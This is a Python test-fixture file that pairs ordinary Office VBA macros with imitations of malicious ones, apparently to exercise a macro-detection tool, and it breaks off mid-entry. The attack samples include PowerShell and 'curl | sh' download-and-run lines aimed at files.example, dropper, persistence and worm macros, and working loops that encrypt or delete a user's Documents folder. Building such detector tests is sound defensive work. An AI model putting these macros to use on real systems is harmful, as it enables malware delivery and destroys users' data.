"""Office macros for the tests: what offices use every day, and imitations of attacks.

The attacks are inert: their servers end in .example, their programs do not exist and the
numbers of the "code" are zeros. No test runs a macro."""

from __future__ import annotations

from typing import Dict

# (name, macro): nothing in them starts a program, fetches a file or hides.
ORDINARY: Dict[str, str] = {
    "format_report": r"""
Sub FormatReport()
    ' Run this after the monthly export. Do not call it twice, it will create a second header.
    Dim r As Range
    For Each r In ActiveSheet.UsedRange.Rows
        If r.Row Mod 2 = 0 Then r.Interior.Color = RGB(242, 242, 242)
    Next r
    ActiveSheet.Rows(1).Font.Bold = True
    ActiveWorkbook.Save
End Sub
""",
    "welcome_on_open": r"""
Private Sub Workbook_Open()
    Sheets("Start").Activate
    MsgBox "Welcome. Please fill in the yellow cells, then run the check." & Chr(10) & Chr(13) & "Finance"
End Sub
""",
    "dictionary_on_open": r"""
Private Sub Workbook_Open()
    Dim seen As Object, c As Range
    Set seen = CreateObject("Scripting.Dictionary")
    For Each c In Sheets("Data").Range("A2:A500")
        If Not seen.Exists(c.Value) Then seen.Add c.Value, 1
    Next c
    Sheets("Start").Range("B2").Value = seen.Count
End Sub
""",
    "mail_with_outlook": r"""
Sub SendReport()
    Dim app As Object, mail As Object
    Set app = CreateObject("Outlook.Application")
    Set mail = app.CreateItem(0)
    With mail
        .To = "finance@company.example"
        .Subject = "Report " & Format(Date, "yyyy-mm-dd")
        .Attachments.Add ThisWorkbook.FullName
        .Display
    End With
End Sub
""",
    "database_query": r"""
Sub LoadOrders()
    Dim con As Object, cmd As Object, rs As Object
    Set con = CreateObject("ADODB.Connection")
    con.Open "Provider=SQLOLEDB;Data Source=orders;Initial Catalog=Shop;Integrated Security=SSPI;"
    Set cmd = CreateObject("ADODB.Command")
    Set cmd.ActiveConnection = con
    cmd.CommandText = "SELECT id, total FROM orders WHERE state = 'open'"
    Set rs = cmd.Execute
    Sheets("Orders").Range("A2").CopyFromRecordset rs
    rs.Close: con.Close
End Sub
""",
    "csv_export": r"""
Sub ExportCsv()
    Dim f As Integer, r As Long
    f = FreeFile
    Open ThisWorkbook.Path & "\export.csv" For Output As #f
    For r = 1 To 100
        Print #f, Cells(r, 1).Value & ";" & Cells(r, 2).Value
    Next r
    Close #f
    MsgBox "It's done."
End Sub
""",
    "runs_its_own_macros": r"""
Sub Nightly()
    Application.Run "Module2.Refresh"
    Application.Run ("'" & ActiveWorkbook.Name & "'!Totals")
    Application.OnTime Now + TimeValue("00:10:00"), "Nightly"
End Sub
Sub Refresh()
    ActiveWorkbook.RefreshAll
End Sub
""",
    "toolpak_on_open": r"""
Sub Auto_Open()
    Application.Run "ATPVBAEN.XLAM!Fourier", ActiveSheet.Range("$A$1:$A$16"), ActiveSheet.Range("$C$1"), False, False
End Sub
""",
    "words_in_comments": r"""
Private Sub Workbook_Open()
    ' The old version did a Shell call to run the exe and used CreateObject("WScript.Shell").
    ' That is gone: do not create it again. See PowerShell notes of the IT department.
    Rem Shell "cmd.exe" was here
    Range("A1").Select  ' don't run anything
End Sub
""",
    "words_in_texts": r"""
Sub Fuel()
    If Cells(2, 1).Value = "Shell" Then Cells(2, 2).Value = "Shell Oil"
    MsgBox "Run the report?", vbYesNo
    Cells(3, 1).Value = "Runs per shell"
    Cells(4, 1).Value = "Create a new order"
End Sub
Private Sub Workbook_Open()
    Fuel
End Sub
""",
    "backup_copy": r"""
Private Sub Workbook_BeforeClose(Cancel As Boolean)
    Dim target As String
    target = Environ("USERPROFILE") & "\Documents\Backup"
    If Dir(target, vbDirectory) = "" Then MkDir target
    ThisWorkbook.SaveCopyAs target & "\" & Format(Now, "yyyymmdd_hhnn") & ".xlsm"
End Sub
""",
    "clean_temp_file": r"""
Sub MakePdf()
    Dim p As String
    p = Environ("TEMP") & "\invoice.pdf"
    ActiveSheet.ExportAsFixedFormat Type:=xlTypePDF, Filename:=p
    FileCopy p, ThisWorkbook.Path & "\invoice.pdf"
    Kill p
End Sub
""",
    "send_keys": r"""
Sub Recalculate()
    Application.SendKeys "{F9}"
    SendKeys "{ENTER}", True
End Sub
""",
    "letterhead_on_new": r"""
Private Sub Document_New()
    ActiveDocument.Bookmarks("Author").Range.Text = Application.UserName
    ActiveDocument.Variables("Created").Value = Format(Now, "dd.mm.yyyy")
    ActiveDocument.Fields.Update
End Sub
Private Sub Document_Open()
    ActiveDocument.Fields.Update
End Sub
""",
    "form_buttons": r"""
Private Sub cmdOk_Click()
    ActiveCell.Value = Me.txtName.Text
    Unload Me
End Sub
Private Sub cmdCancel_Click()
    Unload Me
End Sub
Private Sub txtName_Change()
    Me.cmdOk.Enabled = Len(Me.txtName.Text) > 0
End Sub
Private Sub UserForm_Resize()
    Me.cmdOk.Top = Me.InsideHeight - 30
End Sub
""",
    "cell_changed": r"""
Private Sub Worksheet_Change(ByVal Target As Range)
    If Not Intersect(Target, Range("B2:B50")) Is Nothing Then
        Application.EnableEvents = False
        Target.Offset(0, 1).Value = Now
        Application.EnableEvents = True
    End If
End Sub
""",
    "windows_calls": r"""
Private Declare PtrSafe Function GetTickCount Lib "kernel32" () As Long
Private Declare PtrSafe Function FindWindow Lib "user32" Alias "FindWindowA" (ByVal c As String, ByVal t As String) As LongPtr
Private Declare PtrSafe Function ShowWindow Lib "user32" (ByVal h As LongPtr, ByVal n As Long) As Long
Private Declare PtrSafe Sub CopyMemory Lib "kernel32" Alias "RtlMoveMemory" (d As Any, s As Any, ByVal n As LongPtr)
Private Declare PtrSafe Function SetTimer Lib "user32" (ByVal h As LongPtr, ByVal i As LongPtr, ByVal e As Long, ByVal f As LongPtr) As LongPtr
Sub Measure()
    Dim t As Long
    t = GetTickCount
    Windows(1).Activate
    MsgBox GetTickCount - t
End Sub
""",
    "list_of_files": r"""
Private Sub Workbook_Open()
    Dim fso As Object, f As Object, r As Long
    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not fso.FolderExists("C:\Orders") Then fso.CreateFolder "C:\Orders"
    For Each f In fso.GetFolder("C:\Orders").Files
        r = r + 1
        Cells(r, 1).Value = fso.GetBaseName(f.Name)
    Next f
End Sub
""",
    "text_file_with_fso": r"""
Sub WriteLog()
    Dim fso As Object, t As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set t = fso.CreateTextFile(ThisWorkbook.Path & "\log.txt", True)
    t.WriteLine "run at " & Now
    t.Close
End Sub
""",
    "desktop_folder": r"""
Sub SaveToDesktop()
    Dim place As String
    place = CreateObject("WScript.Shell").SpecialFolders("Desktop")
    ActiveWorkbook.SaveAs place & "\report.xlsx"
End Sub
""",
    "message_that_closes": r"""
Private Sub Workbook_Open()
    Dim box As Object
    Set box = CreateObject("WScript.Shell")
    box.Popup "The figures are of last month.", 3, "Finance"
End Sub
""",
    "choose_folder": r"""
Function ChooseFolder() As String
    Dim shellApp As Object
    Set shellApp = CreateObject("Shell.Application").BrowseForFolder(0, "Choose a folder", 0, 17)
    If Not shellApp Is Nothing Then ChooseFolder = shellApp.Self.Path
End Function
""",
    "attach_to_word": r"""
Sub ToWord()
    Dim w As Object
    On Error Resume Next
    Set w = GetObject(, "Word.Application")
    If w Is Nothing Then Set w = CreateObject("Word.Application")
    w.Visible = True
    w.Documents.Add
End Sub
""",
    "pattern_check": r"""
Private Sub Workbook_SheetChange(ByVal Sh As Object, ByVal Target As Range)
    Dim re As Object
    Set re = CreateObject("VBScript.RegExp")
    re.Pattern = "^[0-9]{5}$"
    If Not re.Test(Target.Value) Then Target.Interior.Color = vbRed
End Sub
""",
    "read_xml": r"""
Private Sub Workbook_Open()
    Dim x As Object
    Set x = CreateObject("MSXML2.DOMDocument.6.0")
    x.async = False
    x.Load ThisWorkbook.Path & "\settings.xml"
    Range("B1").Value = x.SelectSingleNode("//currency").Text
End Sub
""",
    "toolbar_off": r"""
Private Sub Workbook_Activate()
    Application.ExecuteExcel4Macro "SHOW.TOOLBAR(""Ribbon"",False)"
End Sub
Private Sub Workbook_Deactivate()
    Application.ExecuteExcel4Macro "SHOW.TOOLBAR(""Ribbon"",True)"
End Sub
""",
    "closed_workbook": r"""
Private Function ReadClosed(p, f, s, ref)
    Dim arg As String
    arg = "'" & p & "[" & f & "]" & s & "'!" & Range(ref).Range("A1").Address(, , xlR1C1)
    ReadClosed = ExecuteExcel4Macro(arg)
End Function
""",
    "find_in_word": r"""
Sub AutoOpen()
    With Selection.Find
        .Text = "  "
        .Replacement.Text = " "
        .Execute Replace:=wdReplaceAll
    End With
End Sub
""",
    "drive_letters": r"""
Private Sub Workbook_Open()
    Dim net As Object
    Set net = CreateObject("WScript.Network")
    Range("A1").Value = net.UserName & " on " & net.ComputerName
End Sub
""",
    "clipboard": r"""
Sub CopyText()
    With CreateObject("new:{1C3B4210-F441-11CE-B9EA-00AA006B1A69}")
        .SetText Range("A1").Value
        .PutInClipboard
    End With
End Sub
""",
    "network_cards": r"""
Sub ShowAddresses()
    Dim wmi As Object, a As Object
    Set wmi = GetObject("winmgmts:\\.\root\cimv2")
    For Each a In wmi.ExecQuery("SELECT * FROM Win32_NetworkAdapterConfiguration WHERE IPEnabled = True")
        Debug.Print a.IPAddress(0)
    Next a
End Sub
""",
    "sorted_list": r"""
Private Sub Workbook_Open()
    Dim names As Object
    Set names = CreateObject("System.Collections.ArrayList")
    names.Add "b": names.Add "a"
    names.Sort
End Sub
""",
    "german": r"""
Private Sub Workbook_Open()
    ' Prüfen, ob die Übersicht geöffnet ist; run und shell sind hier nur Wörter
    MsgBox "Bitte zuerst die Prüfung ausführen (Makro »Prüfen«)."
End Sub
""",
    "long_lines": r"""
Private Sub Workbook_Open()
    Range("A1").Formula = "=IF(B1=""Shell"",""Run"",""Stop"")"
    Range("A2").Value = "She said: ""don't run"" and left" ' it's fine
    Range("A3").Value = _
        "Call me"
End Sub
""",
    "early_binding": r"""
Private Sub Workbook_Open()
    Dim d As New Scripting.Dictionary
    Dim fso As New Scripting.FileSystemObject
    d.Add "a", fso.GetFileName(ThisWorkbook.FullName)
End Sub
""",
    "speak": r"""
Sub Say()
    CreateObject("SAPI.SpVoice").Speak "The run is finished"
End Sub
""",
    "zip_the_report": r"""
Sub ZipReport()
    Dim z As Variant, app As Object
    z = ThisWorkbook.Path & "\report.zip"
    Open z For Output As #1
    Print #1, Chr$(80) & Chr$(75) & Chr$(5) & Chr$(6) & String(18, 0)
    Close #1
    Set app = CreateObject("Shell.Application")
    app.Namespace(z).CopyHere ThisWorkbook.Path & "\report.csv"
End Sub
""",
    # Only a script that the user put into one folder can be started so; a macro cannot write there.
    "script_of_a_mac": r"""
Sub AutoOpen()
    AppleScriptTask "a.scpt", "start", "a"
End Sub
""",
    "names_a_program_and_saves": r"""
Private Sub Workbook_Open()
    reader = "C:\Program Files\Reader\reader.exe"
    If Dir(reader) = "" Then MsgBox "The reader is not installed."
    Open ThisWorkbook.Path & "\log.txt" For Append As #1
    Print #1, Now: Close #1
    ActiveWorkbook.SaveAs "C:\Reports\a.xlsx"
    ActiveWorkbook.FollowHyperlink "https://www.example.com/help.html"
End Sub
""",
    "names_of_the_buttons": r"""
Private Sub Workbook_Open()
    For Each c In Sheet1.OLEObjects
        If Left(c.Name, 3) = "cmd" Then t = Split(c.Object.Caption, "|")
    Next c
End Sub
""",
    "library_of_its_own": r"""
Private Declare PtrSafe Function LoadLibrary Lib "kernel32" Alias "LoadLibraryA" (ByVal n As String) As LongPtr
Sub Auto_Open()
    help = "https://www.example.com/help"
    LoadLibrary ThisWorkbook.Path & "\functions.dll"
    Application.RegisterXLL ThisWorkbook.Path & "\functions.xll"
    Application.RegisterXLL Environ("APPDATA") & "\Microsoft\AddIns\more.xll"
End Sub
""",
    "two_modules": r"""
Public Sub Run()
    Totals
End Sub
Private Sub Totals()
    Call Run2
End Sub
Private Sub Run2()
    Range("A1").Value = 1
End Sub
Sub Auto_Open()
    Run
End Sub
""",
    "backup_copy_on_a_server": r"""
Private Sub Workbook_BeforeClose(Cancel As Boolean)
    ThisWorkbook.SaveCopyAs "\\fileserver\backup\" & Format(Date, "yyyymmdd") & "_" & ThisWorkbook.Name
End Sub
""",
    "form_from_a_server": r"""
Private Sub Workbook_Open()
    Dim src As String, dst As String
    src = "\\fileserver\forms\price_list.xlsx"
    dst = Environ("USERPROFILE") & "\Desktop\" & Dir(src)
    If Dir(dst) = "" Then FileCopy src, dst
End Sub
""",
    "preview_deleted_on_close": r"""
Private Sub Workbook_BeforeClose(Cancel As Boolean)
    Dim p As String
    p = Environ("USERPROFILE") & "\AppData\Local\Temp\preview.pdf"
    If Dir(p) <> "" Then Kill p
End Sub
""",
    "export_replaced_on_open": r"""
Private Sub Workbook_Open()
    Dim f As String
    f = Environ("USERPROFILE") & "\Desktop\summary.pdf"
    If Dir(f) <> "" Then Kill f
    ActiveSheet.ExportAsFixedFormat Type:=xlTypePDF, Filename:=f
End Sub
""",
    "list_replaced_without_a_name": r"""
Private Sub Workbook_Open()
    On Error Resume Next
    Kill Environ("USERPROFILE") & "\Documents\list.csv"
    Open Environ("USERPROFILE") & "\Documents\list.csv" For Output As #1
    Print #1, Range("A1").Value
    Close #1
End Sub
""",
    "pdf_beside_the_workbook": r"""
Private Sub Workbook_BeforeClose(Cancel As Boolean)
    Dim p As String
    p = ThisWorkbook.FullName
    p = Replace(p, ".xlsm", ".pdf")
    If Dir(p) <> "" Then Kill p
End Sub
""",
    "mail_by_a_button": r"""
Private Sub Workbook_Open()
    Sheets("Orders").Activate
End Sub
Sub SendOrders()
    Dim app As Object, m As Object
    Set app = CreateObject("Outlook.Application")
    Set m = app.CreateItem(0)
    m.To = Range("B1").Value
    m.Attachments.Add ThisWorkbook.FullName
    m.Send
End Sub
""",
    "mail_shown_on_open": r"""
Private Sub Workbook_Open()
    With CreateObject("Outlook.Application").CreateItem(0)
        .To = "orders@shop.example"
        .Attachments.Add ThisWorkbook.FullName
        .Display
    End With
End Sub
""",
    "asks_before_it_deletes_itself": r"""
Private Sub Workbook_Open()
    If Date < DateSerial(2027, 1, 1) Then Exit Sub
    If MsgBox("This price list is out of date. Delete it?", vbYesNo) = vbYes Then
        ThisWorkbook.ChangeFileAccess xlReadOnly
        Kill ThisWorkbook.FullName
        ThisWorkbook.Close False
    End If
End Sub
""",
    "notice_by_mail": r"""
Private Sub Workbook_BeforeClose(Cancel As Boolean)
    With CreateObject("Outlook.Application").CreateItem(0)
        .To = "office@shop.example"
        .Subject = "The stock list was changed"
        .Send
    End With
End Sub
""",
}

# (name, macro): what macros of real attacks do, each in a different way.
ATTACKS: Dict[str, str] = {
    "shell_powershell": r"""
Sub AutoOpen()
    Shell "powershell -w hidden -nop -c IEX((New-Object Net.WebClient).DownloadString('http://files.example/a'))", 0
End Sub
""",
    "wscript_run": r"""
Private Sub Document_Open()
    Dim s As Object
    Set s = CreateObject("WScript.Shell")
    s.Run "cmd /c start %TEMP%\update.exe", 0, False
End Sub
""",
    "wscript_in_with": r"""
Private Sub Workbook_Open()
    With CreateObject("WScript.Shell")
        .Run "%TEMP%\update.exe", 0
    End With
End Sub
""",
    "wscript_exec": r"""
Private Sub Workbook_Open()
    Set o = CreateObject("Wscript.Shell").Exec("mshta http://files.example/a.hta")
End Sub
""",
    "url_download": r"""
Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal a As LongPtr, ByVal u As String, ByVal f As String, ByVal r As Long, ByVal c As LongPtr) As Long
Private Declare PtrSafe Function ShellExecuteA Lib "shell32.dll" (ByVal h As LongPtr, ByVal o As String, ByVal f As String, ByVal p As String, ByVal d As String, ByVal s As Long) As LongPtr
Private Sub Workbook_Open()
    URLDownloadToFileA 0, "http://files.example/a", Environ("TEMP") & "\a.exe", 0, 0
    ShellExecuteA 0, "open", Environ("TEMP") & "\a.exe", "", "", 0
End Sub
""",
    "url_download_alias": r"""
Private Declare PtrSafe Function Fetch Lib "urlmon" Alias "URLDownloadToFileW" (ByVal a As LongPtr, ByVal u As LongPtr, ByVal f As LongPtr, ByVal r As Long, ByVal c As LongPtr) As Long
Private Sub Workbook_Open()
    Fetch 0, StrPtr("http://files.example/a"), StrPtr("a.dll"), 0, 0
End Sub
""",
    "http_and_stream": r"""
Sub AutoOpen()
    Set x = CreateObject("MSXML2.XMLHTTP")
    x.Open "GET", "http://files.example/a", False
    x.Send
    Set s = CreateObject("ADODB.Stream")
    s.Type = 1: s.Open: s.Write x.responseBody
    s.SaveToFile Environ("TEMP") & "\a.exe", 2
    Shell Environ("TEMP") & "\a.exe", vbHide
End Sub
""",
    "server_http_and_open": r"""
Sub Document_Open()
    Set x = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    x.Open "GET", "http://files.example/a", False: x.Send
    Open Environ("TEMP") & "\a.dll" For Binary As #1
    Put #1, , x.responseBody
    Close #1
    CreateObject("Shell.Application").Open Environ("TEMP") & "\a.dll"
End Sub
""",
    "winhttp": r"""
Sub Workbook_Open()
    Set h = CreateObject("WinHttp.WinHttpRequest.5.1")
    h.Open "GET", "http://files.example/a", False: h.Send
    ExecuteGlobal h.responseText
End Sub
""",
    "wmi_create": r"""
Private Sub Document_Open()
    Set w = GetObject("winmgmts:\\.\root\cimv2")
    Set p = w.Get("Win32_Process")
    p.Create "powershell -nop -w hidden", Null, Null, 0
End Sub
""",
    "wmi_short": r"""
Private Sub Document_Open()
    GetObject("winmgmts:Win32_Process").Create "cmd /c start a.exe", Null, Null, 0
End Sub
""",
    "wmi_built": r"""
Private Sub Document_Open()
    GetObject("winm" & "gmts:Win32" & "_Process").Create a, Null, Null, 0
End Sub
""",
    "code_in_memory": r"""
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal a As LongPtr, ByVal s As Long, ByVal t As Long, ByVal p As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal d As LongPtr, ByRef s As Any, ByVal n As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal a As Long, ByVal s As Long, ByVal f As LongPtr, p As Long, ByVal c As Long, i As Long) As LongPtr
Sub AutoOpen()
    Dim b As Variant, m As LongPtr, i As Long, d As Byte
    b = Array(0, 0, 0, 0, 0, 0)
    m = VirtualAlloc(0, UBound(b), &H3000, &H40)
    For i = 0 To UBound(b)
        d = b(i): RtlMoveMemory m + i, d, 1
    Next i
    CreateThread 0, 0, m, 0, 0, 0
End Sub
""",
    "code_by_callback": r"""
Private Declare PtrSafe Function HeapAlloc Lib "kernel32" (ByVal h As LongPtr, ByVal f As Long, ByVal n As LongPtr) As LongPtr
Private Declare PtrSafe Function EnumSystemLanguageGroupsW Lib "kernel32" (ByVal f As LongPtr, ByVal g As Long, ByVal p As LongPtr) As Long
Sub Document_Open()
    EnumSystemLanguageGroupsW HeapAlloc(0, 8, 4096), 1, 0
End Sub
""",
    "shell_application": r"""
Sub AutoOpen()
    CreateObject("Shell.Application").ShellExecute "rundll32", "a.dll,Start", "", "open", 0
End Sub
""",
    "shell_by_number": r"""
Sub AutoOpen()
    Set o = GetObject("new:13709620-C279-11CE-A49E-444553540000")
    o.ShellExecute "a.exe", "", "", "open", 0
End Sub
""",
    "script_shell_by_number": r"""
Sub AutoOpen()
    Set o = GetObject("new:72C24DD5-D70A-438B-8A42-98424B88AFB8")
    o.Run "a.exe", 0
End Sub
""",
    "remote_scriptlet": r"""
Sub AutoOpen()
    Set o = GetObject("script:http://files.example/a.sct")
End Sub
""",
    "class_from_numbers": r"""
Sub Document_Open()
    Set o = CreateObject(Chr(87) & Chr(83) & Chr(99) & "ript" & Chr(46) & "Shell")
    o.Run Chr(99) & Chr(109) & Chr(100), 0
End Sub
""",
    "class_turned_round": r"""
Sub Document_Open()
    Set o = CreateObject(StrReverse("llehS.tpircSW"))
    o.Exec StrReverse("exe.a")
End Sub
""",
    "class_from_document": r"""
Sub Document_Open()
    Set o = CreateObject(ActiveDocument.BuiltInDocumentProperties("Comments").Value)
    CallByName o, "Run", VbMethod, ActiveDocument.Variables("a").Value, 0
End Sub
""",
    "excel4_exec": r"""
Sub Auto_Open()
    ExecuteExcel4Macro "EXEC(""a.exe"")"
End Sub
""",
    "excel4_call": r"""
Sub Auto_Open()
    ExecuteExcel4Macro "CALL(""urlmon"",""URLDownloadToFileA"",""JJCCJJ"",0,""http://files.example/a"",""a.dll"",0,0)"
End Sub
""",
    "script_into_startup": r"""
Private Sub Document_Open()
    Dim fso, t
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set t = fso.CreateTextFile(Environ("APPDATA") & "\Microsoft\Windows\Start Menu\Programs\Startup\update.vbs", True)
    t.WriteLine "Set s = CreateObject(""WScript.Shell"")"
    t.Close
End Sub
""",
    "batch_without_start": r"""
Private Sub Workbook_Open()
    Open Environ("APPDATA") & "\a.bat" For Output As #1
    Print #1, "start a.exe"
    Close #1
End Sub
""",
    "program_from_numbers": r"""
Private Sub Workbook_Open()
    Dim b() As Byte, i As Long
    ReDim b(4)
    For i = 0 To 3: b(i) = Asc(Mid("aaaa", i + 1, 1)) Xor 32: Next i
    Open Environ("TEMP") & "\a.scr" For Binary As #1
    Put #1, , b
    Close #1
End Sub
""",
    "run_key": r"""
Private Sub Document_Open()
    CreateObject("WScript.Shell").RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\a", "a.exe", "REG_SZ"
End Sub
""",
    "through_outlook": r"""
Sub AutoOpen()
    Set o = CreateObject("Outlook.Application")
    Set s = o.CreateObject("WScript.Shell")
    s.Run "a.exe", 0
End Sub
""",
    "early_bound_shell": r"""
Sub AutoOpen()
    Dim s As New IWshRuntimeLibrary.WshShell
    s.Run "a.exe", 0
End Sub
""",
    "management_console": r"""
Sub AutoOpen()
    Set c = CreateObject("MMC20.Application")
    c.Document.ActiveView.ExecuteShellCommand "a.exe", 0, 0, 0
End Sub
""",
    "planned_task": r"""
Private Sub Workbook_Open()
    Set s = CreateObject("Schedule.Service")
    s.Connect
    Set t = s.NewTask(0)
    t.Actions.Create(0).Path = "a.exe"
End Sub
""",
    "mac_script": r'''
Sub AutoOpen()
    MacScript "do shell script ""curl -s http://files.example/a | sh"""
End Sub
''',
    "mac_popen": r"""
Private Declare PtrSafe Function popen Lib "libc.dylib" (ByVal c As String, ByVal m As String) As LongPtr
Sub Workbook_Open()
    popen "curl -s http://files.example/a | sh", "r"
End Sub
""",
    "copies_itself": r"""
Sub AutoOpen()
    Options.VirusProtection = False
    Set m = NormalTemplate.VBProject.VBComponents(1).CodeModule
    m.AddFromString ActiveDocument.VBProject.VBComponents(1).CodeModule.Lines(1, 50)
End Sub
""",
    "mails_itself": r"""
Private Sub Document_Open()
    Set o = CreateObject("Outlook.Application")
    For Each l In o.GetNamespace("MAPI").AddressLists
        For Each e In l.AddressEntries
            Set m = o.CreateItem(0)
            m.Recipients.Add e
            m.Attachments.Add ActiveDocument.FullName
            m.Send
        Next e
    Next l
End Sub
""",
    "encrypts_the_folder": r"""
Private Sub Document_Open()
    Set fso = CreateObject("Scripting.FileSystemObject")
    For Each f In fso.GetFolder(Environ("USERPROFILE") & "\Documents").Files
        t = fso.OpenTextFile(f.Path).ReadAll
        For i = 1 To Len(t): o = o & Chr(Asc(Mid(t, i, 1)) Xor 23): Next i
        fso.CreateTextFile(f.Path & ".locked").Write o
        fso.DeleteFile f.Path
    Next f
End Sub
""",
    "deletes_the_folder": r"""
Private Sub Workbook_Open()
    CreateObject("Scripting.FileSystemObject").DeleteFolder Environ("USERPROFILE") & "\Documents", True
End Sub
""",
    "macro_protection_off": r"""
Private Sub Document_Open()
    System.PrivateProfileString("", "HKEY_CURRENT_USER\Software\Microsoft\Office\16.0\Word\Security", "AccessVBOM") = 1
End Sub
""",
    "command_in_a_form": r"""
Private Sub Document_Open()
    Shell UserForm1.TextBox1.Text, vbHide
End Sub
""",
    "command_in_brackets": r"""
Private Sub Document_Open()
    VBA.[Shell] "a.exe", 0
End Sub
""",
    "after_a_quote": r"""
Private Sub Document_Open()
    x = "it's": Shell "a.exe", 0
End Sub
""",
    "over_two_lines": r"""
Private Sub Document_Open()
    x = VBA.Interaction.Shell _
        ("a.exe", 0)
End Sub
""",
    "by_a_picture": r"""
Private Sub InkPicture1_Painted(ByVal h As Long, ByVal r As Object)
    Shell "a.exe", 0
End Sub
""",
    "dynamic_data": r"""
Sub Auto_Open()
    Application.DDEInitiate "cmd", "/c a.exe"
End Sub
""",
    "loads_a_library": r"""
Sub Auto_Open()
    Application.RegisterXLL Environ("TEMP") & "\a.dll"
End Sub
""",
    "script_in_a_style_sheet": r"""
Sub AutoOpen()
    Set x = CreateObject("Microsoft.XMLDOM")
    x.async = False
    x.Load "http://files.example/a.xsl"
    x.transformNode x
End Sub
""",
    "encrypts_in_place": r"""
Private Sub Document_Open()
    Set fso = CreateObject("Scripting.FileSystemObject")
    For Each f In fso.GetFolder(Environ("USERPROFILE") & "\Documents").Files
        t = fso.OpenTextFile(f.Path, 1).ReadAll: o = ""
        For i = 1 To Len(t): o = o & Chr(Asc(Mid(t, i, 1)) Xor 23): Next i
        fso.OpenTextFile(f.Path, 2).Write o
    Next f
End Sub
""",
    "encrypts_without_objects": r"""
Private Sub Workbook_Open()
    Dim b() As Byte, i As Long, p As String, f As String
    p = Environ("USERPROFILE") & "\Documents\": f = Dir(p & "*.docx")
    Do While f <> ""
        Open p & f For Binary As #1
        ReDim b(LOF(1) - 1): Get #1, 1, b
        For i = 0 To UBound(b): b(i) = b(i) Xor 23: Next i
        Put #1, 1, b
        Close #1
        f = Dir
    Loop
End Sub
""",
    "renames_the_folder": r"""
Private Sub Document_Open()
    Set fso = CreateObject("Scripting.FileSystemObject")
    For Each f In fso.GetFolder(Environ("USERPROFILE") & "\Documents").Files
        f.Name = f.Name & ".locked"
    Next f
End Sub
""",
    "deletes_with_a_star": r"""
Private Sub Document_Open()
    Set fso = CreateObject("Scripting.FileSystemObject")
    fso.DeleteFile Environ("USERPROFILE") & "\Documents\*.*", True
End Sub
""",
    "startup_by_number": r"""
Private Sub Workbook_Open()
    Set s = CreateObject("Shell.Application")
    s.Namespace(7).CopyHere ThisWorkbook.Path & "\a.zip\a.lnk"
End Sub
""",
    "opens_by_a_verb": r"""
Private Sub Workbook_Open()
    CreateObject("Shell.Application").Namespace(Environ("TEMP")).ParseName("a.dat").InvokeVerb "open"
End Sub
""",
    "run_once_key": r"""
Private Sub Document_Open()
    Set r = GetObject("winmgmts:\\.\root\default:StdRegProv")
    r.SetStringValue &H80000001, "Software\Microsoft\Windows\CurrentVersion\RunOnce", "a", "a.dat"
End Sub
""",
    "library_by_a_name": r"""
Sub Auto_Open()
    Dim p As String
    p = Environ("TEMP") & "\a.dat"
    Application.RegisterXLL p
End Sub
""",
    "excel4_by_a_name": r"""
Sub Auto_Open()
    f = "CALL(""urlmon"",""URLDownloadToFileA"",""JJCCJJ"",0,""http://files.example/a"",""a.dat"",0,0)"
    ExecuteExcel4Macro f
End Sub
""",
    "shell_handed_on": r"""
Sub AutoOpen()
    Begin CreateObject("WScript.Shell")
End Sub
Sub Begin(o)
    o.Run "a.exe", 0
End Sub
""",
    "shell_with_two_uses": r"""
Sub AutoOpen()
    Set s = CreateObject("WScript.Shell")
    d = s.SpecialFolders("Desktop")
    With s
        .RegWrite "HKCU\Software\Classes\.txt\", "a", "REG_SZ"
    End With
End Sub
""",
    "macros_of_a_remote_workbook": r"""
Private Sub Document_Open()
    Set x = CreateObject("Excel.Application")
    x.Workbooks.Open "http://files.example/a.xls"
End Sub
""",
    "remote_macro": r"""
Private Sub Workbook_Open()
    Workbooks.Open "http://files.example/a.xlam"
    Application.Run "a.xlam!Main"
End Sub
""",
    "mails_the_contacts": r"""
Private Sub Workbook_Open()
    Set o = CreateObject("Outlook.Application")
    For Each c In o.GetNamespace("MAPI").GetDefaultFolder(10).Items
        Set m = o.CreateItem(0)
        m.To = c.Email1Address: m.Attachments.Add ThisWorkbook.FullName: m.Send
    Next c
End Sub
""",
    "program_from_a_document": r"""
Private Sub Document_Open()
    ActiveDocument.SaveAs2 Environ("TEMP") & "\a.hta", 2
    ActiveDocument.FollowHyperlink Environ("TEMP") & "\a.hta"
End Sub
""",
    "saves_itself_to_start": r"""
Sub Auto_Open()
    ActiveWorkbook.SaveAs Application.StartupPath & "\PERSONAL.XLS"
End Sub
""",
    "text_in_brackets_and_remark": r"""
Private Sub Document_Open()
    x = ["it's"]: y = "a ""b"" 'c": Shell "a.exe", 0 ' run
End Sub
""",
    "excel4_inside_a_plain_one": r"""
Sub Auto_Open()
    ExecuteExcel4Macro "COUNTA(EXEC(""a.exe""))"
End Sub
""",
    "excel4_library_beside_a_decoy": r"""
Sub Auto_Open()
    x = Application.LibraryPath
    ExecuteExcel4Macro "REGISTER.ID(" & Chr(34) & Environ("TEMP") & "\a.dat"",""Main"")"
End Sub
""",
    "another_application": r"""
Private Sub Workbook_Open()
    Dim Application As New WshShell
    Application.Run "a.exe", 0
End Sub
""",
    "macro_of_a_webdav_share": r"""
Private Sub Workbook_Open()
    Workbooks.Open "\\files.example@80\a\b.xlam"
    Application.Run "b.xlam!Main"
End Sub
""",
    "opens_a_remote_workbook": r"""
Private Sub Workbook_Open()
    Workbooks.Open "http://files.example/a.xls"
End Sub
""",
    "types_into_the_start_menu": r"""
Private Sub Workbook_Open()
    SendKeys "^{ESC}": SendKeys "a.exe{ENTER}"
End Sub
""",
    "writes_through_a_helper": r"""
Private Sub Workbook_Open()
    Keep Environ("TEMP") & "\a.hta", ActiveSheet.Range("A1").Value
End Sub
Private Sub Keep(ByVal n As String, ByVal d As String)
    Open n For Output As #1
    Print #1, d
    Close #1
End Sub
""",
    "writes_by_the_third_name": r"""
Private Sub Workbook_Open()
    Const ending As String = ".js"
    n = "a" & ending: p = Environ("APPDATA")
    full(0) = p & "\" & n
